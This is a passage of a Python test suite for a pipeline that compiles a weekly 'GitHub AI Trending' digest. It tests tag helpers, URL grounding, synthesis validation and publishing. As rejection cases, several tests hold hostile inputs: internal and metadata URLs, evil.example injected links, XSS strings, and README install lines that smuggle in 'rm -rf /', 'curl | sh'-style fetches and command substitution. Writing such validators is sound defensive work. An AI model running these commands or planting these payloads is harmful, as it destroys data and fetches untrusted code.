                "acme/in-future-edition",
            },
        )
        self.assertTrue(c_minor.major_release_return)
        self.assertTrue(c_nonsemver.major_release_return)

    def test_is_major_release_and_prerelease_helpers(self):
        self.assertTrue(is_prerelease_tag("v2.0.0-rc.1"))
        self.assertTrue(is_prerelease_tag("v1.0.0-beta.2"))
        # PEP 440 / non-hyphenated prerelease tags
        self.assertTrue(is_prerelease_tag("v0.7.0rc1"))
        self.assertTrue(is_prerelease_tag("1.0.0a1"))
        self.assertTrue(is_prerelease_tag("2.0.0b2"))
        self.assertTrue(is_prerelease_tag("v1.2.0.dev3"))
        self.assertFalse(is_prerelease_tag("v2.0.0"))
        self.assertFalse(is_prerelease_tag("2026.12"))
        self.assertFalse(is_prerelease_tag("v1.2.3+cu121"))

        # Build-number tags (e.g. llama.cpp bNNNN)
        self.assertTrue(is_build_number_tag("b4812"))
        self.assertTrue(is_build_number_tag("B9001"))
        self.assertFalse(is_build_number_tag("v1.0.0"))
        self.assertFalse(is_build_number_tag("2026.12"))

        self.assertFalse(is_major_release_tag("v2.0.0-rc.1", {"v1.0.0"}))
        self.assertTrue(is_major_release_tag("v2.0.0", {"v1.4.0"}))
        self.assertTrue(is_major_release_tag("v1.0.0", set()))
        self.assertFalse(is_major_release_tag("v1.4.1", {"v1.4.0"}))
        self.assertFalse(is_major_release_tag("v2.0.0", {"v2.0.0"}))

    def test_package_prefixed_patch_release_does_not_bring_a_project_back(self):
        start, end = _edition_window_bounds(date(2026, 12, 24), 7)

        def returns(tag, prior=()):
            repo = RepoCandidate(
                full_name="acme/kit",
                owner="acme",
                name="kit",
                html_url="https://github.com/acme/kit",
            )
            repo.latest_release_tag = tag
            repo.latest_release_published_at = "2026-12-24T01:00:00Z"
            return is_qualifying_return_release(
                repo, prior, date(2026, 12, 10), window_start=start, window_end=end
            )

        for tag in ("@acme/cli@0.3.52", "cli/v0.3.52", "cli-v0.3.52", "v0.3.52"):
            self.assertFalse(returns(tag), tag)
            self.assertFalse(returns(tag, ["@acme/cli@0.3.50"]), tag)
        self.assertTrue(returns("@acme/cli@0.4.0", ["@acme/cli@0.3.50"]))
        self.assertTrue(returns("release-2026-12"))

    def test_build_number_tags_blocked_from_watchlist_and_returning_releases(self):
        series = ensure_github_series()
        Digest.objects.create(
            series=series,
            external_id="2026-11-29",
            status=Digest.STATUS_PUBLISHED,
            title="Prior Edition",
            digest_date=date(2026, 11, 29),
            payload_json={
                "meta": {
                    "featured_repos": [
                        {"full_name": "ggml-org/llama.cpp", "release_tag": "b4700"}
                    ]
                }
            },
        )
        c_build = RepoCandidate(
            full_name="ggml-org/llama.cpp",
            owner="ggml-org",
            name="llama.cpp",
            html_url="https://github.com/ggml-org/llama.cpp",
            latest_release_tag="b4812",
            latest_release_published_at="2026-12-05T12:00:00Z",
        )
        kept, skipped = filter_recently_featured(
            [c_build],
            lookback_days=21,
            ref_date=date(2026, 12, 6),
            since_days=7,
            exclude_date=date(2026, 12, 6),
        )
        self.assertEqual(kept, [])
        self.assertEqual(skipped, 1)

        # Watchlist lane must also ignore bare build-number tags like b4812
        def fake_urlopen(req, timeout=15):
            if "/repos/ggml-org/llama.cpp/releases" in req.full_url:
                return _FakeHTTPResponse(
                    [
                        {
                            "id": 4812,
                            "tag_name": "b4812",
                            "html_url": "https://github.com/ggml-org/llama.cpp/releases/tag/b4812",
                            "published_at": "2026-12-05T12:00:00Z",
                            "draft": False,
                            "prerelease": False,
                            "body": "Automated build.",
                        }
                    ]
                )
            raise AssertionError(f"Unexpected URL: {req.full_url}")

        with patch("blog.github_roundup.urlopen", side_effect=fake_urlopen):
            found = discover_watchlist_releases(
                ref_date=date(2026, 12, 6),
                since_days=7,
                watchlist=["ggml-org/llama.cpp"],
            )
        self.assertEqual(found, [])

    def test_memory_scan_ignores_runner_ups_from_also_in_inbox(self):
        series = ensure_github_series()
        prior, _ = submit_digest(
            series=series,
            title="GitHub AI Trending — November 29, 2026",
            digest_date=date(2026, 11, 29),
            edition_headline="Prior Edition",
            edition_number=1,
            lede="Prior week lede.",
            sections=[
                {
                    "heading": "Agents & MCP",
                    "items": [
                        {
                            "title": "acme/featured-last-week",
                            "url": "https://github.com/acme/featured-last-week",
                            "paragraphs": ["Featured repository from last week."],
                        }
                    ],
                }
            ],
            also_in_inbox=[
                {
                    "sender": "Rust · 420★",
                    "title": "runner/eligible-this-week — Great tool",
                    "url": "https://github.com/runner/eligible-this-week",
                }
            ],
            also_heading="Also trending on GitHub",
            meta={
                "featured_repos": [
                    {"full_name": "acme/featured-last-week", "release_tag": "v1.0.0"}
                ]
            },
        )

        publish_digest(prior)
        c_featured = RepoCandidate(
            full_name="acme/featured-last-week",
            owner="acme",
            name="featured-last-week",
            html_url="https://github.com/acme/featured-last-week",
        )
        c_runner = RepoCandidate(
            full_name="runner/eligible-this-week",
            owner="runner",
            name="eligible-this-week",
            html_url="https://github.com/runner/eligible-this-week",
        )
        kept, skipped = filter_recently_featured(
            [c_featured, c_runner],
            lookback_days=21,
            ref_date=date(2026, 12, 6),
            since_days=7,
            exclude_date=date(2026, 12, 6),
        )
        self.assertEqual([r.canonical_key for r in kept], ["runner/eligible-this-week"])
        self.assertEqual(skipped, 1)


class GroundingSynthesisJevAndDossierTests(TestCase):
    def test_homepage_validation_rejects_localhost_ports_private_ips_and_credentials(
        self,
    ):
        bad_urls = [
            "http://localhost:8000/docs",
            "http://localhost/docs",
            "http://127.0.0.1:9000",
            "http://10.0.0.5/internal",
            "http://192.168.1.10/guide",
            "http://172.16.0.4/",
            "http://169.254.169.254/latest/meta-data",
            "http://[::1]:8080/docs",
            "https://user:secret@example.com/docs",
            "https://mybox.local/docs",
            "https://service.internal/api",
        ]
        for bad in bad_urls:
            self.assertEqual(_clean_verified_homepage(bad), "", f"Should reject {bad}")
        self.assertEqual(
            _clean_verified_homepage("https://docs.example.dev/guide?utm_source=gh"),
            "https://docs.example.dev/guide",
        )

    def test_per_repo_url_grounding_blocks_cross_repo_release_links_and_prose_links(
        self,
    ):
        repos = _sample_candidates()[:2]
        repo_url_map = {r.canonical_key: allowed_urls_for_repo(r) for r in repos}
        allowed = allowed_urls_for_repos(repos)

        payload = {
            "title": "Headline",
            "lede": "Summary with [link](https://evil.example/x)",
            "sections": [
                {
                    "heading": GITHUB_SECTION_LABELS["agents"],
                    "items": [
                        {
                            "repo_key": "acme/agent-orchestrator",
                            "title": "acme/agent-orchestrator",
                            "url": "https://github.com/acme/agent-orchestrator",
                            "paragraphs": [
                                "See [docs](https://evil.example/bad) for details."
                            ],
                            "sources": [
                                {
                                    "name": "GitHub",
                                    "url": "https://github.com/acme/agent-orchestrator",
                                },
                                {
                                    # Repo B's valid release URL on Repo A's story -> MUST be stripped!
                                    "name": "Wrong Repo Release",
                                    "url": "https://github.com/fastml/tiny-vllm/releases/tag/v0.4.0",
                                },
                                {
                                    "name": "Correct Release",
                                    "url": "https://github.com/acme/agent-orchestrator/releases/tag/v1.0.0",
                                },
                            ],
                        }
                    ],
                }
            ],
            "also_in_inbox": [
                {
                    "sender": "Rust",
                    "title": "fastml/tiny-vllm",
                    "url": "https://github.com/fastml/tiny-vllm",
                },
                {
                    "sender": "Bad",
                    "title": "invented/repo",
                    "url": "https://github.com/invented/repo",
                },
            ],
        }

        cleaned = enforce_grounded_github_urls(
            payload, allowed, repo_url_map=repo_url_map
        )
        item0 = cleaned["sections"][0]["items"][0]
        self.assertEqual(
            item0["sources"][0]["url"], "https://github.com/acme/agent-orchestrator"
        )
        self.assertEqual(item0["sources"][1]["url"], "")
        self.assertEqual(
            item0["sources"][2]["url"],
            "https://github.com/acme/agent-orchestrator/releases/tag/v1.0.0",
        )
        self.assertNotIn("https://evil.example", cleaned["lede"])
        self.assertNotIn("https://evil.example", item0["paragraphs"][0])
        self.assertEqual(cleaned["also_in_inbox"][1]["url"], "")

    def _valid_llm_output_for_two(self):
        return {
            "title": "Agent Orchestrator and Tiny-vLLM Ship Stable AI Releases",
            "lede": "Two open-source AI repositories shipped stable releases in the past 7 days.",
            "tags": ["github", "open-source", "agents", "inference"],
            "top_stories": [
                {
                    "section": GITHUB_SECTION_LABELS["agents"],
                    "title": "acme/agent-orchestrator",
                    "blurb": "Replayable MCP tool sandboxing reached v1.0.0.",
                },
                {
                    "section": GITHUB_SECTION_LABELS["models"],
                    "title": "fastml/tiny-vllm",
                    "blurb": "Rust and CUDA 4-bit quantized inference reached v0.4.0.",
                },
            ],
            "sections": [
                {
                    "heading": GITHUB_SECTION_LABELS["agents"],
                    "dek": "Deterministic tool loops.",
                    "items": [
                        {
                            "repo_key": "acme/agent-orchestrator",
                            "title": "acme/agent-orchestrator",
                            "dek": "Replayable MCP workflows hit v1.0.0.",
                            "paragraphs": [
                                "Agent Orchestrator isolates MCP tools inside replayable workflow sandboxes.",
                                "It carries an MIT license with observed pyproject.toml and tests files.",
                            ],
                            "what_changed": "Shipped stable v1.0.0 with replayable MCP traces.",
                            "adopt_when": "You need deterministic replay for Python MCP workflows.",
                            "skip_caveat": "Requires Python 3.11+ and OPENAI_API_KEY.",
                            "incumbent_comparison": "Lighter checkpoint model than full workflow engines.",
                            "pull_quote": {
                                "text": "reproducible checkpoints and sandboxing",
                                "attribution": "acme/agent-orchestrator README",
                            },
                            "why_it_matters": "Replayable traces make multi-step tool failures debuggable.",
                            "deep_dive": "MIT licensed with v1.0.0 released Dec 5.",
                        }
                    ],
                },
                {
                    "heading": GITHUB_SECTION_LABELS["models"],
                    "dek": "Quantized inference systems.",
                    "items": [
                        {
                            "repo_key": "fastml/tiny-vllm",
                            "title": "fastml/tiny-vllm",
                            "dek": "Rust/CUDA quantized serving ships v0.4.0.",
                            "paragraphs": [
                                "Maintainer benchmarks report 180 tokens/sec on 4-bit quantized models on consumer GPUs without a stated baseline.",
                            ],
                            "what_changed": "Shipped v0.4.0 quantized inference server.",
                            "adopt_when": "You want a single Rust binary for local CUDA serving.",
                            "skip_caveat": "Requires CUDA 12.1 and NVIDIA GPU; hardware baseline omitted.",
                            "incumbent_comparison": "",
                            "pull_quote": {
                                "text": "This quote was totally invented by the model",
                                "attribution": "Fake",
                            },
                            "why_it_matters": "Lower serving overhead helps single-GPU local inference.",
                            "deep_dive": "Apache-2.0 licensed Rust/CUDA server.",
                        }
                    ],
                },
            ],
            "through_line": "Inspectable local runtimes and replayable MCP tooling led this edition.",
        }

    def test_openai_synthesis_uses_local_schema_attaches_python_facts_and_strips_fake_quotes(
        self,
    ):
        # Morning Digest schema must remain untouched!
        self.assertIsNot(GITHUB_ROUNDUP_SCHEMA, OPENAI_DIGEST_SCHEMA)
        self.assertNotIn(
            "repo_key",
            OPENAI_DIGEST_SCHEMA["properties"]["sections"]["items"]["properties"][
                "items"
            ]["items"]["properties"],
        )

        repos = _sample_candidates()[:2]
        score_repository_signals(repos, ref_date=date(2026, 12, 6))
        selected, _ = select_repos_with_runner_ups(repos, max_items=2)

        fake_openai_resp = {
            "choices": [
                {"message": {"content": json.dumps(self._valid_llm_output_for_two())}}
            ]
        }

        with patch(
            "blog.github_roundup._http_post_json_with_backoff",
            return_value=fake_openai_resp,
        ) as mock_post:
            result = synthesize_github_with_openai(
                selected, "2026-12-06", api_key="sk-test", model="gpt-6-luna"
            )

        self.assertEqual(mock_post.call_count, 1)
        sent_body = mock_post.call_args[0][1]
        self.assertEqual(
            sent_body["response_format"]["json_schema"]["schema"], GITHUB_ROUNDUP_SCHEMA
        )

        items = [it for sec in result["sections"] for it in sec["items"]]
        self.assertEqual(len(items), 2)
        by_key = {it["repo_key"]: it for it in items}
        # Verbatim README pull quote kept; invented pull quote stripped!
        self.assertEqual(
            by_key["acme/agent-orchestrator"]["pull_quote"]["text"],
            "reproducible checkpoints and sandboxing",
        )
        self.assertEqual(by_key["fastml/tiny-vllm"]["pull_quote"]["text"], "")
        # Dating and section assignment are independent of generated prose.
        lead = next(it for it in items if it["is_lead"])
        self.assertEqual(result["sections"][0]["heading"], "The Big Shift")
        self.assertEqual(lead["repo_meta"]["weekly_date"], "2026-12-05")
        self.assertNotIn("chart", lead)
        # Repo meta attached deterministically
        self.assertEqual(
            by_key["acme/agent-orchestrator"]["repo_meta"]["license_spdx"], "MIT"
        )
        self.assertEqual(
            by_key["acme/agent-orchestrator"]["repo_meta"]["quick_try"],
            ["uv tool install agent-orchestrator"],
        )

    def test_synthesis_validation_rejects_missing_duplicate_unknown_and_prose_links(
        self,
    ):
        repos = _sample_candidates()[:2]
        score_repository_signals(repos, ref_date=date(2026, 12, 6))
        selected, _ = select_repos_with_runner_ups(repos, max_items=2)

        # 1. Missing repo
        bad_missing = self._valid_llm_output_for_two()
        bad_missing["sections"] = bad_missing["sections"][:1]
        with self.assertRaises(GitHubSynthesisValidationError):
            validate_and_assemble_github_payload(bad_missing, selected)

        # 2. Duplicate repo
        bad_dup = self._valid_llm_output_for_two()
        bad_dup["sections"][1]["items"][0]["repo_key"] = "acme/agent-orchestrator"
        with self.assertRaises(GitHubSynthesisValidationError):
            validate_and_assemble_github_payload(bad_dup, selected)

        # 3. Unknown repo
        bad_unknown = self._valid_llm_output_for_two()
        bad_unknown["sections"][1]["items"][0]["repo_key"] = "invented/hallucinated"
        with self.assertRaises(GitHubSynthesisValidationError):
            validate_and_assemble_github_payload(bad_unknown, selected)

        # 4. Embedded prose link
        bad_link = self._valid_llm_output_for_two()
        first_item = bad_link["sections"][0]["items"][0]
        bad_para = "Check [this site](https://evil.example/x) right now."
        first_item["paragraphs"][0] = bad_para
        with self.assertRaises(GitHubSynthesisValidationError):
            validate_and_assemble_github_payload(bad_link, selected)

    def test_prose_validation_allows_code_generics_and_rejects_html_and_inline_style(
        self,
    ):
        repos = _sample_candidates()[:2]
        score_repository_signals(repos, ref_date=date(2026, 12, 6))
        selected, _ = select_repos_with_runner_ups(repos, max_items=2)

        # Benign Rust/TS generics and CLI placeholders must pass without triggering fallback
        generics_ok = self._valid_llm_output_for_two()
        generics_ok["sections"][0]["items"][0]["paragraphs"][0] = (
            "Exposes Option<String>, Vec<u8>, and Result<T, E> APIs; install via "
            "pip install <pkg> for local workflows."
        )
        assembled = validate_and_assemble_github_payload(generics_ok, selected)
        first_para = assembled["sections"][0]["items"][0]["paragraphs"][0]
        self.assertIn("Option<String>", first_para)
        self.assertIn("Vec<u8>", first_para)
        self.assertIn("Result<T, E>", first_para)
        self.assertIn("pip install <pkg>", first_para)

        # Actual HTML tags and inline style= must be rejected
        for bad_prose in (
            "Injects <script>alert(1)</script> into output.",
            "Renders with style=color:red inline styling.",
            "Wraps output in <div class='x'>blocks</div>.",
            "Contains <img src=x onerror=alert(1)>.",
        ):
            bad = self._valid_llm_output_for_two()
            bad["sections"][0]["items"][0]["paragraphs"][0] = bad_prose
            with self.assertRaises(
                GitHubSynthesisValidationError, msg=f"Should reject: {bad_prose}"
            ):
                validate_and_assemble_github_payload(bad, selected)

    def test_quick_try_extractor_rejects_dangerous_shell_and_install_tokens(self):
        readme = (
            "# Risky & Safe Tool\n\n"
            "## Installation\n\n"
            "```bash\n"
            "docker run --privileged -v /:/host alpine:latest\n"
            "pip install --extra-index-url https://evil.example/simple sneaky-pkg\n"
            "pip install --index-url https://evil.example/simple sneaky-pkg\n"
            "pip install git+https://evil.example/repo.git\n"
            "pip install $(curl evil.example)\n"
            "uv add `whoami`\n"
            "npm install foo && rm -rf /\n"
            "cargo install foo | sh\n"
            "pip install foo > /tmp/out\n"
            "pip install foo; id\n"
            "uv tool install safe-agent-cli\n"
            "cargo install safe-vllm\n"
            "```\n"
        )
        dossier = extract_readme_dossier(readme, repo_html_url="https://github.com/a/b")
        self.assertEqual(
            dossier["quick_try_commands"],
            ["uv tool install safe-agent-cli", "cargo install safe-vllm"],
        )

    def test_jev_triage_applies_scores_and_rejects_malformed_answers(self):
        repos = _sample_candidates()[:2]
        score_repository_signals(repos, ref_date=date(2026, 12, 6))

        jev_responses = [
            {
                "answers": {
                    "signal": {"noul": 0.91},
                    "novelty": {"noul": 0.84},
                    "section": {"choice": "agents"},
                    "depth": {"choice": "feature"},
                }
            },
            {
                "answers": {
                    "signal": {"noul": 0.35},
                    "novelty": {"noul": 0.25},
                    "section": {"choice": "models"},
                    "depth": {"choice": "brief"},
                }
            },
        ]

        with patch(
            "blog.github_roundup._http_post_json_with_backoff",
            side_effect=jev_responses,
        ):
            for r in repos:
                score_repo_with_jev(r, api_key="jev_test")

        selected, runner_ups = select_repos_with_runner_ups(
            repos, min_signal=0.60, jev_used=True, max_items=10
        )
        self.assertEqual(len(selected), 1)
        self.assertEqual(selected[0].full_name, "acme/agent-orchestrator")
        self.assertEqual(runner_ups, [])

        # Malformed Jev responses (NaN, bool, out of range, bad section) must raise GitHubRoundupError
        for bad_resp in (
            {
                "answers": {
                    "signal": {"noul": True},
                    "novelty": {"noul": 0.5},
                    "section": {"choice": "agents"},
                    "depth": {"choice": "brief"},
                }
            },
            {
                "answers": {
                    "signal": {"noul": float("nan")},
                    "novelty": {"noul": 0.5},
                    "section": {"choice": "agents"},
                    "depth": {"choice": "brief"},
                }
            },
            {
                "answers": {
                    "signal": {"noul": 1.5},
                    "novelty": {"noul": 0.5},
                    "section": {"choice": "agents"},
                    "depth": {"choice": "brief"},
                }
            },
            {
                "answers": {
                    "signal": {"noul": 0.8},
                    "novelty": {"noul": 0.5},
                    "section": {"choice": "unknown_sec"},
                    "depth": {"choice": "brief"},
                }
            },
        ):
            with patch(
                "blog.github_roundup._http_post_json_with_backoff",
                return_value=bad_resp,
            ):
                with self.assertRaises(GitHubRoundupError):
                    score_repo_with_jev(repos[0], api_key="jev_test")

    def test_deterministic_fallback_honesty_tickers_and_readme_dossier(self):
        # README with no stated requirements stays "Not stated" and copies exact commands only
        dossier_minimal = extract_readme_dossier(
            "# Minimal Tool\nA small library with no install commands.",
            repo_html_url="https://github.com/a/minimal",
        )
        self.assertEqual(dossier_minimal["requirements_summary"], "Not stated")
        self.assertEqual(dossier_minimal["quick_try_commands"], [])

        repos = _sample_candidates()
        score_repository_signals(repos, ref_date=date(2026, 12, 6))
        selected, runner_ups = select_repos_with_runner_ups(repos, max_items=4)
        self.assertEqual(len(selected), 4)
        self.assertEqual(len(runner_ups), 1)

        payload = build_deterministic_payload(
            selected, digest_date="2026-12-06", total_scanned=42, since_days=7
        )
        serialized = json.dumps(payload).lower()
        # No unsupported hype/cadence/adoption claims
        self.assertNotIn("strong developer pull", serialized)
        self.assertNotIn("practical demand", serialized)
        self.assertNotIn("active shipping cadence", serialized)

        lead_items = [
            item
            for sec in payload["sections"]
            for item in sec["items"]
            if item.get("is_lead")
        ]
        self.assertEqual(len(lead_items), 1)
        self.assertIn("2026-12-05", lead_items[0]["repo_meta"]["why_now"])
        self.assertNotIn("average stars/day", serialized)
        self.assertIn("repo_meta", lead_items[0])

        tickers, label = build_github_tickers(
            selected, total_scanned=42, ref_date=date(2026, 12, 6), since_days=7
        )
        ticker_names = [t["name"] for t in tickers]
        self.assertEqual(
            ticker_names,
            [
                "Window",
                "Scanned",
                "New Repos",
                "Releases",
                "Stars Gained",
                "Cross-checked",
                "Evidence",
                "Top Lang",
            ],
        )
        self.assertNotIn("Total Stars", ticker_names)
        self.assertIn("Last 7 Days", label)
        self.assertIn("Nov 30", label)
        self.assertIn("Dec 6, 2026", label)

    def test_watchlist_hard_cap_keeps_majority_last_7_days_new_repos(self):
        from .github_roundup import format_roundup_title

        self.assertEqual(
            format_roundup_title(date(2026, 12, 8), since_days=7),
            "GitHub AI Trending \u2014 Dec 2\u20138, 2026",
        )
        self.assertEqual(
            format_roundup_title(date(2026, 12, 6), since_days=7),
            "GitHub AI Trending \u2014 Nov 30 \u2013 Dec 6, 2026",
        )
        cands = []
        # 5 high-scoring established watchlist releases spread across sections
        for i in range(5):
            r = _sample_candidates(2026, 12, 8)[i % 3]
            r.full_name = f"bigorg{i}/engine-{i}"
            r.owner = f"bigorg{i}"
            r.name = f"engine-{i}"
            r.html_url = f"https://github.com/bigorg{i}/engine-{i}"
            r.is_watchlist = True
            r.stars = 50000
            r.stars_gained = 900
            cands.append(r)
        # 6 brand-new 7-day breakout repos across all 4 sections
        for i in range(6):
            r = _sample_candidates(2026, 12, 8)[i % 4]
            r.full_name = f"builder{i}/fresh-ai-{i}"
            r.owner = f"builder{i}"
            r.name = f"fresh-ai-{i}"
            r.html_url = f"https://github.com/builder{i}/fresh-ai-{i}"
            r.is_watchlist = False
            r.stars = r.stars_gained = 250 + i * 20
            cands.append(r)
        score_repository_signals(cands, ref_date=date(2026, 12, 8), since_days=7)
        selected, _ = select_repos_with_runner_ups(
            cands, jev_used=False, max_items=9, max_watchlist_slots=3
        )
        watchlist_selected = [r for r in selected if r.is_watchlist]
        new_selected = [r for r in selected if not r.is_watchlist]
        self.assertLessEqual(len(watchlist_selected), 3)
        self.assertEqual(len(new_selected), 6)


class HackerStackCorroborationTests(TestCase):
    def test_canonical_url_matching_dated_discussions_and_no_noise_rescue(self):
        # URL variant (.git + uppercase) matches acme/agent-orchestrator
        res_match = Resource.objects.create(
            url="https://www.github.com/Acme/Agent-Orchestrator.git",
            title="Agent Orchestrator",
            category="agents",
            curated=True,
            corroboration=0.8,
        )
        # Recent in-window HN discussion
        Evidence.objects.create(
            resource=res_match,
            source="hn",
            source_id="hn-1",
            thread_id="hn-1",
            discussion_url="https://news.ycombinator.com/item?id=420001",
            title="Show HN: Agent Orchestrator",
            points=312,
            comments=89,
            published_at=datetime(2026, 12, 5, 14, 0, tzinfo=dt_timezone.utc),
        )
        # Older historical Lobsters discussion (outside 7-day window!)
        Evidence.objects.create(
            resource=res_match,
            source="lobsters",
            source_id="lob-1",
            thread_id="lob-1",
            discussion_url="https://lobste.rs/s/abc123/agent_orchestrator",
            title="Agent Orchestrator",
            points=44,
            comments=12,
            published_at=datetime(2026, 10, 10, 12, 0, tzinfo=dt_timezone.utc),
        )

        # Similar name that must NOT match acme/agent-orchestrator
        res_similar = Resource.objects.create(
            url="https://github.com/acme/agent-orchestrator-pro",
            title="Agent Orchestrator Pro",
            category="agents",
            curated=True,
        )
        Evidence.objects.create(
            resource=res_similar,
            source="hn",
            source_id="hn-2",
            thread_id="hn-2",
            discussion_url="https://news.ycombinator.com/item?id=420002",
            title="Pro",
            points=500,
            comments=200,
            published_at=datetime(2026, 12, 5, 15, 0, tzinfo=dt_timezone.utc),
        )

        # Curated awesome-list in HackerStack must NOT rescue excluded noise!
        Resource.objects.create(
            url="https://github.com/lists/awesome-agents",
            title="Awesome Agents",
            category="agents",
            curated=True,
            corroboration=1.0,
        )

        cands = _sample_candidates()[:2]
        noise = RepoCandidate(
            full_name="lists/awesome-agents",
            owner="lists",
            name="awesome-agents",
            html_url="https://github.com/lists/awesome-agents",
            description="Curated list of AI agents.",
            stars=5000,
            language="",
            topics=["awesome", "agents"],
            root_entries=["README.md"],
            root_fetch_status="ok",
        )
        pool = [*cands, noise]
        matched = lookup_hackerstack_corroboration(
            pool, ref_date=date(2026, 12, 6), since_days=7
        )

        self.assertIn("acme/agent-orchestrator", matched)
        self.assertNotIn("fastml/tiny-vllm", matched)
        ao = cands[0]
        self.assertTrue(ao.hackerstack_curated)
        self.assertEqual(len(ao.hackerstack_discussions), 2)
        # Newest first: HN in_window=True, Lobsters old in_window=False
        self.assertEqual(ao.hackerstack_discussions[0]["source"], "Hacker News")
        self.assertTrue(ao.hackerstack_discussions[0]["in_window"])
        self.assertEqual(ao.hackerstack_discussions[1]["source"], "Lobsters")
        self.assertFalse(ao.hackerstack_discussions[1]["in_window"])
        self.assertEqual(ao.hackerstack_discussions[1]["date"], "2026-10-10")
        # Uses existing HackerStack index route with category & q params (no resource-detail route)
        self.assertTrue(
            ao.hackerstack_url.startswith("/hackerstack/?category=agents&q=")
        )
        # Discussion URLs pass per-repo provenance grounding
        repo_allowed = allowed_urls_for_repo(ao)
        self.assertIn("https://news.ycombinator.com/item?id=420001", repo_allowed)
        self.assertNotIn("https://news.ycombinator.com/item?id=420002", repo_allowed)

        # Curated HackerStack match does NOT rescue excluded noise
        score_repository_signals(pool, ref_date=date(2026, 12, 6), since_days=7)
        selected, runner_ups = select_repos_with_runner_ups(pool, max_items=10)
        self.assertNotIn("lists/awesome-agents", [r.canonical_key for r in selected])
        self.assertNotIn("lists/awesome-agents", [r.canonical_key for r in runner_ups])
        # The research record can retain historical context without citing it this week.
        payload = build_deterministic_payload(selected, digest_date="2026-12-06")
        self.assertIn("420001", json.dumps(payload))
        self.assertNotIn("2026-10-10", json.dumps(payload))


@override_settings(STORAGES=TEST_STORAGES)
class PipelineTemplateAndCommandTests(StarSourcesStub, TestCase):
    def _mock_pipeline_calls(self, cands=None):
        items = cands if cands is not None else _sample_candidates()
        return (
            patch("blog.github_roundup.discover_repositories", return_value=items),
            patch("blog.github_roundup.discover_watchlist_releases", return_value=[]),
            patch(
                "blog.github_roundup.enrich_repositories",
                side_effect=lambda rs, **kw: rs,
            ),
        )

    def test_pipeline_creates_series_respects_auto_publish_retains_edition_on_rerun_and_verifies(
        self,
    ):
        p_disc, p_wl, p_enr = self._mock_pipeline_calls(
            _sample_candidates(2026, 11, 15)
        )
        with (
            p_disc,
            p_wl,
            p_enr,
            patch.dict(
                os.environ, {"OPENAI_API_KEY": "", "JEV_API_KEY": ""}, clear=False
            ),
        ):
            res1 = run_github_roundup_pipeline(
                digest_date="2026-11-15",
                max_items=4,
                use_jev=False,
                use_llm=True,
            )

        from research.models import ResearchRun

        run = ResearchRun.objects.get(pk=res1["run_id"])
        self.assertEqual(run.revision.pk, res1["revision_id"])
        self.assertEqual(run.findings.filter(selected=True).count(), res1["selected"])
        self.assertIn("event_timestamp", run.findings.first().evidence)
        self.assertEqual(run.findings.first().evidence["jev_model"], "")
        self.assertNotIn("token", run.options)
        self.assertEqual(res1["status"], "submitted")
        self.assertEqual(res1["llm_used"], False)
        self.assertTrue(res1["fallback_mode"])
        self.assertEqual(res1["edition_number"], 1)
        self.assertEqual(res1["digest_status"], Digest.STATUS_DRAFT)
        self.assertFalse(FeedItem.objects.exists())

        # Verification succeeds for exact date (draft matches auto_publish=False)
        verified1 = verify_github_roundup_edition("2026-11-15")
        self.assertEqual(verified1["status"], Digest.STATUS_DRAFT)
        self.assertGreaterEqual(verified1["story_count"], 1)

        # Older edition CANNOT satisfy verification for a newer date!
        with self.assertRaises(GitHubRoundupError):
            verify_github_roundup_edition("2026-12-06")

        # Rerunning the same date updates the single digest and retains edition #1
        p_disc_r, p_wl_r, p_enr_r = self._mock_pipeline_calls(
            _sample_candidates(2026, 11, 15)
        )
        with (
            p_disc_r,
            p_wl_r,
            p_enr_r,
            patch.dict(
                os.environ, {"OPENAI_API_KEY": "", "JEV_API_KEY": ""}, clear=False
            ),
        ):
            res1_rerun = run_github_roundup_pipeline(
                digest_date="2026-11-15",
                max_items=4,
                use_jev=False,
                use_llm=False,
            )
        self.assertEqual(res1_rerun["edition_number"], 1)
        self.assertEqual(res1_rerun["digest_id"], res1["digest_id"])
        self.assertFalse(res1_rerun["created"])
        self.assertEqual(
            Digest.objects.filter(series__slug=GITHUB_SERIES_SLUG).count(), 1
        )

        series = Series.objects.get(slug=GITHUB_SERIES_SLUG)
        self.assertEqual(series.name, GITHUB_SERIES_NAME)
        self.assertEqual(series.description, GITHUB_SERIES_DESCRIPTION)

        # When auto_publish=True, internal Dagu runs auto-publish directly (while external agents remain blocked).
        series.auto_publish = True
        series.save(update_fields=["auto_publish"])
        self.assertEqual(
            verify_github_roundup_edition("2026-11-15")["revision_state"], "pending"
        )

        p_disc2, p_wl2, p_enr2 = self._mock_pipeline_calls(
            _sample_candidates(2026, 12, 10)
        )
        with (
            p_disc2,
            p_wl2,
            p_enr2,
            patch.dict(
                os.environ, {"OPENAI_API_KEY": "", "JEV_API_KEY": ""}, clear=False
            ),
        ):
            res2 = run_github_roundup_pipeline(
                digest_date="2026-12-10",
                max_items=4,
                use_jev=False,
                use_llm=False,
            )

        self.assertEqual(res2["edition_number"], 2)
        self.assertEqual(res2["digest_status"], Digest.STATUS_PUBLISHED)
        self.assertEqual(res2["revision_state"], "approved")
        self.assertTrue(FeedItem.objects.exists())
        verified2 = verify_github_roundup_edition("2026-12-10")
        self.assertEqual(verified2["status"], Digest.STATUS_PUBLISHED)

    def test_enrichment_covers_memory_replacements_without_changing_star_order(self):
        series = ensure_github_series()
        Digest.objects.create(
            series=series,
            external_id="2026-12-01",
            status=Digest.STATUS_PUBLISHED,
            title="Prior Edition",
            digest_date=date(2026, 12, 1),
            body_md="- [org/repo-0](https://github.com/org/repo-0)",
            payload_json={
                "meta": {
                    "featured_repos": [
                        {"full_name": f"org/repo-{i}", "release_tag": "v1.0.0"}
                        for i in range(12)
                    ]
                }
            },
        )
        # Create 15 candidates: first 12 are in memory, last 3 are fresh replacements!
        cands = []
        for i in range(15):
            cands.append(
                RepoCandidate(
                    full_name=f"org/repo-{i}",
                    owner=f"org{i}",
                    name=f"repo-{i}",
                    html_url=f"https://github.com/org/repo-{i}",
                    description="Agent evaluation runtime for LLM workflows.",
                    stars=1000 - i * 30,
                    forks=100 - i * 2,
                    language="Python",
                    license_spdx="MIT",
                    topics=["agents", "evals", "mcp"],
                    created_at="2026-12-02T00:00:00Z",
                    pushed_at="2026-12-06T12:00:00Z",
                )
            )
        enriched_calls = []

        def fake_enrich(rs, **kw):
            for r in rs:
                enriched_calls.append(r.canonical_key)
                r.enrichment_attempted = True
                r.enriched = True
                r.root_entries = ["pyproject.toml", "src", "tests"]
                r.root_fetch_status = "ok"
                # A richer repository must not overtake one that gained more stars.
                if r.canonical_key == "org/repo-14":
                    r.latest_release_tag = "v1.0.0"
                    r.latest_release_url = (
                        "https://github.com/org/repo-14/releases/tag/v1.0.0"
                    )
